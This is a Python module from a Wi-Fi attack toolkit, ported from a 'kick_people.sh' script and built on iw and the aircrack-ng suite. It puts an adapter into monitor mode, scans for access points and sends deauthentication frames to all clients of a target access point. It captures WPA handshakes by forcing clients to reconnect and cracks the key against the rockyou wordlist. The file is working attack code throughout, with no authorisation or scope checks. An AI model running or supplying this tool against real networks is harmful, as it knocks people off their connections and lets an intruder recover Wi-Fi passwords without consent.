"""Active Wi-Fi toolkit built on iw, airodump-ng, aireplay-ng and aircrack-ng.

This is a Python port of the standalone ``kick_people.sh`` workflow: verify the
adapter, switch the RTL8188EUS driver when needed, release the interface from
NetworkManager, enable monitor mode, scan for access points, deauthenticate
clients, capture handshakes/pcap files, and crack a captured handshake.

Everything runs as a child process and escalates with non-interactive ``sudo``
when the shell itself is not root, so a missing privilege fails cleanly instead
of hanging on a password prompt.
"""

from __future__ import annotations

import contextlib
import gzip
import os
import re
import shlex
import shutil
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path

from ..utils.env import env
from .network import (
    _parse_airodump_csv,
    ensure_monitor_driver,
    find_airodump,
    interface_wireless_info,
    passive_scan,
    set_channel,
    set_monitor_mode,
    usb_device_id,
)

DEFAULT_USB_ID = "2357:010c"
DEFAULT_DRIVER = "8188eu"
DEFAULT_FALLBACK_DRIVER = "rtl8xxxu"
DEFAULT_SCAN_SECONDS = 15
DEFAULT_DEAUTH_COUNT = 20
DEFAULT_HANDSHAKE_SECONDS = 60
DEFAULT_PCAP_SECONDS = 30

XTERM_COLUMNS = 110
XTERM_ROWS = 32
XTERM_FONT = "Monospace"
XTERM_FONT_SIZE = 14
XTERM_RIGHT_MARGIN = 30
XTERM_TOP_MARGIN = 40

_REQUIRED_TOOLS = (
    "ip",
    "iw",
    "airodump-ng",
    "aireplay-ng",
    "aircrack-ng",
    "lsusb",
    "modinfo",
    "modprobe",
)


def output_dir() -> Path:
    """Return the directory used for scans, captures, and crack logs."""

    return Path(env("WIFI_OUTDIR") or "captures").expanduser()


def wordlist_path() -> Path:
    """Return the configured default wordlist path."""

    return Path(
        env("WORDLIST") or "/usr/share/wordlists/rockyou.txt"
    ).expanduser()


def preferred_driver() -> str:
    return env("WIFI_DRIVER") or DEFAULT_DRIVER


def fallback_driver() -> str:
    return env("WIFI_FALLBACK_DRIVER") or DEFAULT_FALLBACK_DRIVER


def usb_id() -> str:
    return env("WIFI_USB_ID") or DEFAULT_USB_ID


def _find_tool(name: str) -> str | None:
    for candidate in (
        shutil.which(name),
        f"/sbin/{name}",
        f"/usr/sbin/{name}",
        f"/usr/bin/{name}",
    ):
        if candidate and Path(candidate).exists():
            return str(candidate)
    return None


def missing_dependencies() -> list[str]:
    """Return required tools that are not installed."""

    return [name for name in _REQUIRED_TOOLS if _find_tool(name) is None]


def install_hint(missing: list[str]) -> str:
    packages: set[str] = set()
    for name in missing:
        if name in {"airodump-ng", "aireplay-ng", "aircrack-ng"}:
            packages.add("aircrack-ng")
        elif name == "iw":
            packages.add("iw")
        elif name in {"modinfo", "modprobe"}:
            packages.add("kmod")
        elif name == "lsusb":
            packages.add("usbutils")
        else:
            packages.add("iproute2")
    return f"install with: sudo apt install {' '.join(sorted(packages))}"


def _sudo_prefix() -> list[str]:
    if os.geteuid() == 0:
        return []
    return ["sudo"] if sys.stdin.isatty() else ["sudo", "-n"]


def _run(
    command: list[str], *, timeout: int | None = 60
) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        command,
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )


def _run_root(
    command: list[str], *, timeout: int | None = 60
) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [*_sudo_prefix(), *command],
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )


def _spawn_root(command: list[str]) -> subprocess.Popen[str]:
    return subprocess.Popen(
        [*_sudo_prefix(), *command],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        text=True,
    )


def _needs_root(detail: str) -> bool:
    lowered = detail.lower()
    return any(
        marker in lowered
        for marker in ("password", "sudo", "not permitted", "operation not permitted")
    )


def _detail(result: subprocess.CompletedProcess[str]) -> str:
    return (result.stderr or result.stdout or "").strip()


def check_adapter(interface: str) -> tuple[bool, str]:
    """Verify the interface exists, is wireless, and looks like the USB adapter."""

    if not interface:
        return False, "no capture interface is configured"
    base = Path("/sys/class/net") / interface
    if not base.exists():
        return False, f"interface {interface} not found"
    info = interface_wireless_info(interface)
    if not info["wireless"]:
        return False, f"{interface} is not a wireless interface"

    identifier = usb_id()
    if identifier and _find_tool("lsusb") is not None:
        try:
            result = _run(["lsusb", "-d", identifier], timeout=10)
        except (OSError, subprocess.TimeoutExpired):
            result = None
        if result is not None and result.returncode != 0:
            return (
                True,
                f"{interface} is wireless, but USB adapter {identifier} was not detected",
            )
    device = usb_device_id(interface)
    suffix = f" (USB {device})" if device else ""
    return True, f"adapter ready: {interface}{suffix}"


def prepare_network_manager(interface: str) -> tuple[bool, str, str]:
    """Release the interface from NetworkManager, returning its prior state."""

    nmcli = _find_tool("nmcli")
    if nmcli is None:
        return True, "NetworkManager not installed; skipped", "unknown"

    previous = "unknown"
    try:
        state = _run(
            [nmcli, "-g", "GENERAL.MANAGED", "device", "show", interface], timeout=15
        )
        value = (state.stdout or "").strip().lower()
        if value in {"yes", "no"}:
            previous = value
    except (OSError, subprocess.TimeoutExpired):
        pass

    try:
        result = _run_root(
            [nmcli, "device", "set", interface, "managed", "no"], timeout=15
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return False, f"could not release {interface} from NetworkManager: {exc}", previous
    if result.returncode != 0:
        detail = _detail(result)
        if _needs_root(detail):
            return False, "releasing the adapter requires root (sudo)", previous
        return False, detail or "could not release the adapter from NetworkManager", previous
    return True, "NetworkManager released the adapter", previous


def restore_network_manager(interface: str, previous: str) -> str:
    """Restore the interface to its previous NetworkManager managed state."""

    nmcli = _find_tool("nmcli")
    if nmcli is None or previous not in {"yes", "no"}:
        return "NetworkManager state unchanged"
    try:
        result = _run_root(
            [nmcli, "device", "set", interface, "managed", previous], timeout=15
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return f"could not restore NetworkManager state: {exc}"
    if result.returncode != 0:
        return _detail(result) or "could not restore NetworkManager state"
    return f"NetworkManager managed={previous} restored"


def prepare(interface: str) -> tuple[bool, str, str]:
    """Run the full adapter/driver/NetworkManager/monitor-mode setup."""

    missing = missing_dependencies()
    if missing:
        return False, f"missing tools: {', '.join(missing)}; {install_hint(missing)}", "unknown"

    ok, adapter_message = check_adapter(interface)
    if not ok:
        return False, adapter_message, "unknown"

    ok, message = ensure_monitor_driver(
        interface, preferred=preferred_driver(), fallback=fallback_driver()
    )
    if not ok:
        return False, message, "unknown"

    ok, nm_message, previous = prepare_network_manager(interface)
    if not ok:
        return False, nm_message, previous

    ok, monitor_message = set_monitor_mode(interface, enable=True)
    if not ok:
        return False, monitor_message, previous
    return True, f"{adapter_message}; {nm_message}; {monitor_message}", previous


def restore(interface: str, nm_state: str = "unknown") -> str:
    """Return the adapter to managed mode and restore NetworkManager."""

    parts: list[str] = []
    if (Path("/sys/class/net") / interface).exists():
        ok, message = set_monitor_mode(interface, enable=False)
        parts.append(message if ok else f"monitor restore failed: {message}")
    parts.append(restore_network_manager(interface, nm_state))
    return "; ".join(parts)


def xterm_available() -> bool:
    """Return True when tool output can be shown in an xterm popup."""

    if _find_tool("xterm") is None:
        return False
    if not (os.environ.get("DISPLAY") or os.environ.get("WAYLAND_DISPLAY")):
        return False
    override = env("WIFI_XTERM")
    if override is not None:
        return override.strip().lower() not in {"0", "false", "no", "off"}
    return True


def xterm_scan_available() -> bool:
    """Backward-compatible alias for :func:`xterm_available`."""

    return xterm_available()


def _screen_size() -> tuple[int, int]:
    """Return the current screen size in pixels, with a sane fallback."""

    xrandr = _find_tool("xrandr")
    if xrandr is not None:
        with contextlib.suppress(OSError, subprocess.TimeoutExpired):
            result = _run([xrandr, "--current"], timeout=5)
            match = re.search(r"current\s+(\d+)\s*x\s*(\d+)", result.stdout or "")
            if match:
                return int(match.group(1)), int(match.group(2))
    return 1920, 1080


def xterm_geometry() -> str:
    """Return a large xterm geometry docked to the right edge of the screen.

    X11 treats negative offsets as measured from the right/bottom edge, so
    ``-30+40`` keeps the window on the right no matter the actual pixel width.
    """

    width, height = _screen_size()
    columns = max(90, min(XTERM_COLUMNS, width // 10))
    rows = max(24, min(XTERM_ROWS, height // 20))
    return f"{columns}x{rows}-{XTERM_RIGHT_MARGIN}+{XTERM_TOP_MARGIN}"


def _sudo_command(command: list[str]) -> str:
    """Quote a command and prepend sudo when the shell is not root."""

    parts = [*_sudo_prefix(), *command]
    return " ".join(shlex.quote(part) for part in parts)


def _xterm_command(title: str, script: str) -> list[str] | None:
    xterm = _find_tool("xterm")
    if xterm is None:
        return None
    return [
        xterm,
        "-title",
        title,
        "-geometry",
        xterm_geometry(),
        "-fa",
        XTERM_FONT,
        "-fs",
        str(XTERM_FONT_SIZE),
        "-e",
        "bash",
        "-lc",
        script,
    ]


def _run_in_xterm(
    title: str,
    script: str,
    *,
    timeout: int | None,
    log_path: Path | None = None,
    keep_log: bool = False,
) -> tuple[int, str] | None:
    """Run a shell script in xterm and return its exit code and output.

    ``script`` is expected to tee its output to ``log_path`` when one is given,
    so the operator sees it live and the caller can still report errors after
    the window closes. Returns ``None`` when xterm cannot be started.
    """

    command = _xterm_command(title, script)
    if command is None:
        return None
    try:
        process = subprocess.Popen(
            command, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    except OSError:
        return None

    try:
        returncode = process.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        process.terminate()
        with contextlib.suppress(subprocess.TimeoutExpired):
            process.wait(timeout=5)
        returncode = -1

    output = ""
    if log_path is not None:
        with contextlib.suppress(OSError):
            output = log_path.read_text(encoding="utf-8", errors="replace").strip()
        if not keep_log:
            with contextlib.suppress(OSError):
                log_path.unlink()
    return returncode, output


def _scan_with_xterm(
    interface: str, *, seconds: int, directory: Path
) -> tuple[list[dict[str, object]], str | None] | None:
    """Run airodump-ng inside xterm so the operator can watch it work.

    Returns ``None`` when the popup could not be started, which lets ``scan``
    fall back to the silent headless capture.
    """

    xterm = _find_tool("xterm")
    airodump = find_airodump()
    if xterm is None or airodump is None:
        return None

    stamp = int(time.time())
    prefix = directory / f"netaresenal_scan_{stamp}"
    error_log = directory / f".netaresenal_scan_{stamp}.err"
    scan_command = _sudo_command(
        [
            "timeout",
            "-s",
            "INT",
            str(max(1, seconds)),
            airodump,
            "--band",
            "abg",
            "--write",
            str(prefix),
            "--output-format",
            "csv",
            interface,
        ]
    )
    # Start the timer after sudo so a password prompt does not eat scan time.
    # tee keeps errors visible in the window and readable if it closes early.
    script = (
        f"{scan_command} 2> >(tee {shlex.quote(str(error_log))} >&2); sleep 1"
    )
    command = _xterm_command("netaresenal - airodump-ng scan", script)
    if command is None:
        return None

    try:
        process = subprocess.Popen(
            command, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    except OSError:
        return None

    try:
        process.wait(timeout=seconds + 120)
    except subprocess.TimeoutExpired:
        process.terminate()
        with contextlib.suppress(subprocess.TimeoutExpired):
            process.wait(timeout=5)

    csv_path = Path(f"{prefix}-01.csv")
    if not csv_path.exists():
        detail = ""
        with contextlib.suppress(OSError):
            detail = error_log.read_text(encoding="utf-8", errors="replace").strip()
        with contextlib.suppress(OSError):
            error_log.unlink()
        if _needs_root(detail):
            return [], "requires root; grant sudo access or run as root"
        return [], detail or "airodump-ng produced no scan output"

    try:
        text = csv_path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        return [], f"could not read the scan results: {exc}"
    finally:
        with contextlib.suppress(OSError):
            error_log.unlink()

    for candidate in csv_path.parent.glob(f"{prefix.name}-01.*"):
        with contextlib.suppress(OSError):
            candidate.unlink()

    return _parse_airodump_csv(text), None


def scan(
    interface: str,
    *,
    seconds: int = DEFAULT_SCAN_SECONDS,
    popup: bool | None = None,
) -> tuple[list[dict[str, object]], str | None]:
    """Passively scan for access points with airodump-ng.

    When a graphical session and ``xterm`` are available the scan runs in a
    medium window docked to the right side of the screen; otherwise it falls
    back to a silent headless capture.
    """

    directory = output_dir()
    directory.mkdir(parents=True, exist_ok=True)
    if popup is None:
        popup = xterm_scan_available()
    if popup:
        result = _scan_with_xterm(interface, seconds=seconds, directory=directory)
        if result is not None:
            return result
    return passive_scan(interface, seconds=seconds, output_dir=str(directory))


def deauth(
    interface: str,
    bssid: str,
    channel: int | None = None,
    *,
    count: int = DEFAULT_DEAUTH_COUNT,
) -> tuple[bool, str]:
    """Send deauthentication frames to every client of one access point."""

    aireplay = _find_tool("aireplay-ng")
    if aireplay is None:
        return False, "aireplay-ng is not installed (install with: sudo apt install aircrack-ng)"
    if not interface_wireless_info(interface)["monitor_mode"]:
        return False, "interface is not in monitor mode; run `setup` first"
    if channel is not None:
        ok, message = set_channel(interface, channel)
        if not ok:
            return False, message

    command = [aireplay, "--deauth", str(count), "-a", bssid, interface]
    if xterm_available():
        directory = output_dir()
        directory.mkdir(parents=True, exist_ok=True)
        log_path = directory / f".deauth_{_timestamp()}.log"
        script = (
            f"exec > >(tee {shlex.quote(str(log_path))}) 2>&1\n"
            f"{_sudo_command(command)}\n"
            "sleep 2"
        )
        result = _run_in_xterm(
            "netaresenal - aireplay-ng deauth",
            script,
            timeout=150,
            log_path=log_path,
        )
        if result is not None:
            returncode, output = result
            if returncode == 0:
                return True, f"sent {count} deauth frames to {bssid}"
            if _needs_root(output):
                return False, "sending deauth frames requires root (sudo)"
            detail = output.splitlines()[-1] if output else ""
            return False, detail or "aireplay-ng failed"

    try:
        completed = _run_root(command, timeout=90)
    except (OSError, subprocess.TimeoutExpired) as exc:
        return False, f"aireplay-ng failed: {exc}"
    if completed.returncode != 0:
        detail = _detail(completed)
        if _needs_root(detail):
            return False, "sending deauth frames requires root (sudo)"
        return False, detail or "aireplay-ng failed"
    return True, f"sent {count} deauth frames to {bssid}"


def _timestamp() -> str:
    return datetime.now().strftime("%Y%m%d_%H%M%S")


def _capture(
    interface: str,
    bssid: str,
    channel: int | None,
    *,
    seconds: int,
    label: str,
    deauth_clients: bool,
) -> tuple[Path | None, str | None]:
    airodump = find_airodump()
    if airodump is None:
        return None, "airodump-ng is not installed (install with: sudo apt install aircrack-ng)"
    if not interface_wireless_info(interface)["monitor_mode"]:
        return None, "interface is not in monitor mode; run `setup` first"
    if channel is not None:
        ok, message = set_channel(interface, channel)
        if not ok:
            return None, message

    directory = output_dir()
    directory.mkdir(parents=True, exist_ok=True)
    prefix = directory / f"{label}_{_timestamp()}"
    command = [airodump, "-w", str(prefix), "--output-format", "pcap"]
    if channel is not None:
        command.extend(["-c", str(channel)])
    command.extend(["--bssid", bssid, interface])

    if xterm_available():
        log_path = directory / f".{label}_{_timestamp()}.log"
        scan = _sudo_command(
            ["timeout", "-s", "INT", str(max(1, seconds)), *command]
        )
        script = (
            f"exec > >(tee {shlex.quote(str(log_path))}) 2>&1\n"
            f"{scan} &\n"
            "AIRODUMP_PID=$!\n"
        )
        if deauth_clients:
            aireplay = _find_tool("aireplay-ng")
            if aireplay is None:
                return None, "aireplay-ng is not installed"
            deauth_command = _sudo_command(
                [aireplay, "--deauth", "10", "-a", bssid, interface]
            )
            script += f"sleep 3\n{deauth_command}\n"
        script += "wait $AIRODUMP_PID\nsleep 1\n"
        result = _run_in_xterm(
            f"netaresenal - airodump-ng {label}",
            script,
            timeout=seconds + 150,
            log_path=log_path,
        )
        if result is not None:
            _returncode, output = result
            captures = sorted(directory.glob(f"{prefix.name}-*.cap"))
            if captures:
                return captures[-1], None
            if _needs_root(output):
                return None, "capturing requires root (sudo)"
            detail = output.splitlines()[-1] if output else ""
            return None, detail or "airodump-ng produced no capture file"

    try:
        process = _spawn_root(command)
    except OSError as exc:
        return None, f"could not start airodump-ng: {exc}"

    started = time.monotonic()
    while time.monotonic() - started < 8.0:
        if process.poll() is not None or any(
            directory.glob(f"{prefix.name}-*.cap")
        ):
            break
        time.sleep(0.25)
    if process.poll() is not None:
        stderr = process.stderr.read().strip() if process.stderr else ""
        if _needs_root(stderr):
            return None, "capturing requires root (sudo)"
        return None, stderr or "airodump-ng exited immediately"

    if deauth_clients:
        aireplay = _find_tool("aireplay-ng")
        if aireplay is None:
            process.terminate()
            return None, "aireplay-ng is not installed"
        with contextlib.suppress(OSError, subprocess.TimeoutExpired):
            _run_root(
                [aireplay, "--deauth", "10", "-a", bssid, interface], timeout=30
            )

    remaining = seconds - (time.monotonic() - started)
    if remaining > 0:
        time.sleep(remaining)

    process.terminate()
    try:
        process.wait(timeout=10)
    except subprocess.TimeoutExpired:
        process.kill()
        process.wait(timeout=10)

    captures = sorted(directory.glob(f"{prefix.name}-*.cap"))
    if not captures:
        return None, "airodump-ng produced no capture file"
    return captures[-1], None


def capture_handshake(
    interface: str,
    bssid: str,
    channel: int | None,
    *,
    seconds: int = DEFAULT_HANDSHAKE_SECONDS,
) -> tuple[Path | None, str | None]:
    """Capture a WPA handshake while deauthenticating clients to force a reconnect."""

    return _capture(
        interface,
        bssid,
        channel,
        seconds=seconds,
        label="handshake",
        deauth_clients=True,
    )


def capture_pcap(
    interface: str,
    bssid: str,
    channel: int | None,
    *,
    seconds: int = DEFAULT_PCAP_SECONDS,
) -> tuple[Path | None, str | None]:
    """Capture traffic for one access point to a pcap file."""

    return _capture(
        interface,
        bssid,
        channel,
        seconds=seconds,
        label="pcap",
        deauth_clients=False,
    )


def resolve_wordlist(path: str) -> tuple[Path | None, str]:
    """Resolve a wordlist, transparently decompressing ``.gz`` files."""

    candidate = Path(path).expanduser()
    if candidate.suffix == ".gz" and candidate.is_file():
        plain = candidate.with_suffix("")
        if not plain.exists():
            try:
                with gzip.open(candidate, "rb") as source, plain.open("wb") as target:
                    shutil.copyfileobj(source, target)
            except OSError as exc:
                return None, f"could not decompress {candidate}: {exc}"
        candidate = plain
    elif not candidate.is_file():
        compressed = Path(f"{candidate}.gz")
        if compressed.is_file():
            try:
                with gzip.open(compressed, "rb") as source, candidate.open("wb") as target:
                    shutil.copyfileobj(source, target)
            except OSError as exc:
                return None, f"could not decompress {compressed}: {exc}"
    if not candidate.is_file():
        return None, f"wordlist not found: {path}"
    return candidate, ""


def crack(
    cap_file: Path,
    wordlist: str,
    bssid: str | None = None,
) -> tuple[bool, str, Path]:
    """Crack a captured handshake with aircrack-ng and return its log path."""

    aircrack = _find_tool("aircrack-ng")
    directory = output_dir()
    directory.mkdir(parents=True, exist_ok=True)
    log_path = directory / f"crack_{_timestamp()}.log"
    if aircrack is None:
        return (
            False,
            "aircrack-ng is not installed (install with: sudo apt install aircrack-ng)",
            log_path,
        )

    resolved, error = resolve_wordlist(wordlist)
    if resolved is None:
        return False, error, log_path

    command = [aircrack, "-w", str(resolved)]
    if bssid:
        command.extend(["-b", bssid])
    command.append(str(cap_file))

    output: str | None = None
    if xterm_available():
        script = (
            f"exec > >(tee {shlex.quote(str(log_path))}) 2>&1\n"
            f"{_sudo_command(command)}\n"
            "sleep 2\n"
        )
        result = _run_in_xterm(
            "netaresenal - aircrack-ng",
            script,
            timeout=None,
            log_path=log_path,
            keep_log=True,
        )
        if result is not None:
            output = result[1]

    if output is None:
        try:
            completed = _run_root(command, timeout=None)
        except (OSError, subprocess.TimeoutExpired) as exc:
            return False, f"aircrack-ng failed: {exc}", log_path
        output = (completed.stdout or "") + (completed.stderr or "")
        log_path.write_text(output, encoding="utf-8", errors="replace")

    if "KEY FOUND" in output.upper():
        key_lines = [
            line.strip()
            for line in output.splitlines()
            if "KEY FOUND" in line.upper()
        ]
        return True, key_lines[0] if key_lines else "KEY FOUND", log_path
    return False, "crack finished without KEY FOUND", log_path


def parse_scan_csv(path: Path) -> list[dict[str, object]]:
    """Parse an airodump-ng CSV file (kept for callers that own the file)."""

    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return []
    return _parse_airodump_csv(text)
